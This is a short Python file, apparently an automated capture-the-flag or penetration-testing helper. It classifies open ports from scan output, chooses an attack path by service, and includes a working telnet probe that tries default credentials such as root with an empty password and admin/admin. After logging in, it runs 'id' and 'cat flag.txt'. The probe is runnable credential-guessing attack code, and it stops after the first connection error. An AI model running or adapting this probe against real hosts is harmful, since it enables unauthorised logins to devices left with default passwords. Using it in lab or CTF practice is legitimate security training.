from __future__ import annotations
import re, socket, time
SERVICE_HINTS = {21:"ftp",22:"ssh",23:"telnet",25:"smtp",80:"http",110:"pop3",
    143:"imap",443:"https",445:"smb",3306:"mysql",3389:"rdp",5432:"postgres",
    6379:"redis",8080:"http",8443:"https"}
def classify_ports(port_text):
    ports = []
    for line in (port_text or "").splitlines():
        m = re.match(r"(\d+)/tcp\s+open", line.strip())
        if m:
            p = int(m.group(1))
            ports.append((p, SERVICE_HINTS.get(p, "unknown")))
    return ports
def branch_strategy(ports):
    svc = {s for _, s in ports}
    for k in ("telnet","ftp","smb","ssh","redis"):
        if k in svc: return [k]
    if "http" in svc or "https" in svc: return ["web"]
    if "mysql" in svc or "postgres" in svc: return ["db"]
    return ["unknown"]
async def telnet_probe(host, port=23):
    creds = [("root",""),("admin","admin"),("root","root"),("admin","")]
    for user, pw in creds:
        try:
            s = socket.create_connection((host, port), timeout=15)
            s.settimeout(3)
            out = []
            def rd():
                try: out.append(s.recv(4096).decode(errors="replace"))
                except Exception: pass
            time.sleep(0.5); rd()
            s.sendall((user+"\n").encode()); time.sleep(0.5); rd()
            s.sendall((pw+"\n").encode()); time.sleep(0.5); rd()
            s.sendall(b"id\n"); time.sleep(0.5); rd()
            s.sendall(b"cat flag.txt\n"); time.sleep(0.5); rd()
            s.close()
            blob = "".join(out)
            if "uid=" in blob or "flag{" in blob.lower():
                return "TELNET OK user=%s pw=%r\n%s" % (user, pw, blob)
        except Exception as e:
            return "TELNET ERR %s" % e
    return "TELNET: no default creds worked"
